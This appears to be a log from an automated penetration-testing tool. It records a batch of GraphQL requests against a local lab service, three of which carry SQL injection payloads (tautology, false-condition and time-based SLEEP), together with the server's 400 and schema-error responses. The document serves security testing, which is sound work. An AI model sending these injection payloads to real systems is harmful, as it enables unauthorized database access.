# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-1
- **Identifier**: graphql_sqli_url_encoded
- **Call ID**: 3ETjemWRq6GBQJseYJyrvUfttAH

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32841
concurrent: 4
delay-seconds: 0
https: auto
keyword: jobs
max-body-size: 8192
method: GET
paths: |-
    /graphql?query={jobs(jobType:"normal")}
    /graphql?query={jobs(jobType:"' OR '1'='1")}
    /graphql?query={jobs(jobType:"' AND '1'='2")}
    /graphql?query={jobs(jobType:"' OR SLEEP(3)-- ")}
redirect-times: 3
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 4, Delay: 0.00s, Timeout: 15s
[info] Starting concurrent batch requests...
[info] [3/4] /graphql?query={jobs(jobType:"' AND '1'='2")} -> Status: 400, Size: 0 bytes
[info] [4/4] /graphql?query={jobs(jobType:"' OR SLEEP(3)-- ")} -> Status: 400, Size: 0 bytes
[info] [2/4] /graphql?query={jobs(jobType:"' OR '1'='1")} -> Status: 400, Size: 0 bytes
[info] [1/4] /graphql?query={jobs(jobType:"normal")} -> Status: 200, Size: 179 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Request #1: Found keyword 'jobs' in response
[info] Request #1: Found keyword 'jobs' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-248791059.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /graphql?query={jobs(jobType:"' AND '1'='2")}
Status: 400
Size: 0 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
content-type: text/plain; charset=utf-8
Connection: close
Content-Length: 30

Invalid HTTP request received.

--- Request #4 ---
Path: /graphql?query={jobs(jobType:"' OR SLEEP(3)-- ")}
Status: 400
Size: 0 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
content-type: text/plain; charset=utf-8
Connection: close
Content-Length: 30

Invalid HTTP request received.

--- Request #2 ---
Path: /graphql?query={jobs(jobType:"' OR '1'='1")}
Status: 400
Size: 0 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
content-type: text/plain; charset=utf-8
Connection: close
Content-Length: 30

Invalid HTTP request received.

--- Request #1 ---
Path: /graphql?query={jobs(jobType:"normal")}
Status: 200
Size: 179 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
date: Sun, 31 May 2026 06:39:10 GMT
server: uvicorn
content-type: application/json
Content-Length: 179

{"data": null, "errors": [{"message": "Field 'jobs' of type '[Job!]!' must have a selection of subfields. Did you mean 'jobs { ... }'?", "locations": [{"line": 1, "column": 2}]}]}

Keyword Match [jobs]:
   4 | content-type: application/json
   5 | Content-Length: 179
   6 | 
   7 > {"data": null, "errors": [{"message": "Field 'jobs' of type '[Job!]!' must have a selection of subfields. Did you mean 'jobs { ... }'?", "locations": [{"line": 1, "column": 2}]}]}
                                                      ^~~~~                                                                                                                               


Keyword Match [jobs]:
   4 | content-type: application/json
   5 | Content-Length: 179
   6 | 
   7 > {"data": null, "errors": [{"message": "Field 'jobs' of type '[Job!]!' must have a selection of subfields. Did you mean 'jobs { ... }'?", "locations": [{"line": 1, "column": 2}]}]}
                                                                                                                                ^~~~~                                                     



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /graphql?query={jobs(jobType:"' AND '1'='2")}      400      0         
[info] 4      /graphql?query={jobs(jobType:"' OR SLEEP(3)--...   400      0         
[info] 2      /graphql?query={jobs(jobType:"' OR '1'='1")}       400      0         
[info] 1      /graphql?query={jobs(jobType:"normal")}            200      179       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
